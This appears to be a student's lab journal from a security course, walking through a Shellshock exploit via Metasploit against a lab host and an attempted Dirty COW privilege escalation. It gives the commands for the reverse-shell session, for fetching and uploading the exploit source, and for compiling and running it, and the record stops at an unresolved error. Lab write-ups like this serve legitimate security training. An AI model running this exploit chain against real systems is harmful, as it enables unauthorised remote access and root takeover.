### Deliverable 1:

Initiate metasploit instance: `sudo msfconsole`

Enter: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/935511ef-9bd0-439c-8478-b93817e71d9b)

Viewed options: `options` // Provides payload options that can be used with an exploit. An alternative command here can be: `show payloads`

```
set RHOST 10.0.5.23
set TARGETURI /cgi-bin/status
set LHOST eth0
set LPORT 443
```

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/5f9683d0-065d-4f40-ab99-9b6a136171fa)

Enter: `exploit` to deploy the created exploit. 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/ae2f0a83-c197-404c-8ea3-5ae7d29754ab)

To view sessions: `sessions -i` 

Set session with: `sessions -i 1` // Use UID to double check.

Create a shell: `shell` 

Create a bash shell: `python -c 'import pty; pty.spawn("/bin/bash")'`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/dfce8778-feed-426a-8441-ac1de309b3fc)

We can now run commands: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/559e3d18-81fc-4ba5-800c-dca60b0482b2)

Kernel version: `2.6.32`

[Exploit found](https://github.com/firefart/dirtycow)

Switch to local machine desktop: `cd Desktop` then run: `wget https://raw.githubusercontent.com/FireFart/dirtycow/master/dirty.c /tmp/dirty.c`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/75d2245b-6a86-461b-8479-1c8c02a07683)

Now on our metasploit instance run: `ctrl+c` to stop the instance and upload the recently downloaded exploit! 

CMD: `upload /home/champuser/Desktop/dirty.c /tmp/dirty.c`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/cc83a4ff-934d-4e9a-9bcc-6c9806bacea5)

Now open up the bash shell again:  

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/2176c969-7fe0-426b-b1ad-979b32646890)

Change directory: `cd /tmp/dirty.c`

Ran: `gcc dirty.c -o exploit -lcrypt -lpthread`

Run `ls` to see the named file: exploit: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/807bcdfa-4d77-455f-879f-225decfe5b8b)

Change the exploit file permissions with: `chmod +x exploit`

Run the exploit: `./exploit` 

Kept running into this error: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/187845a2-870c-477c-a4aa-b9bc0f045f4e)


### Deliverable 2:

### Deliverable 3: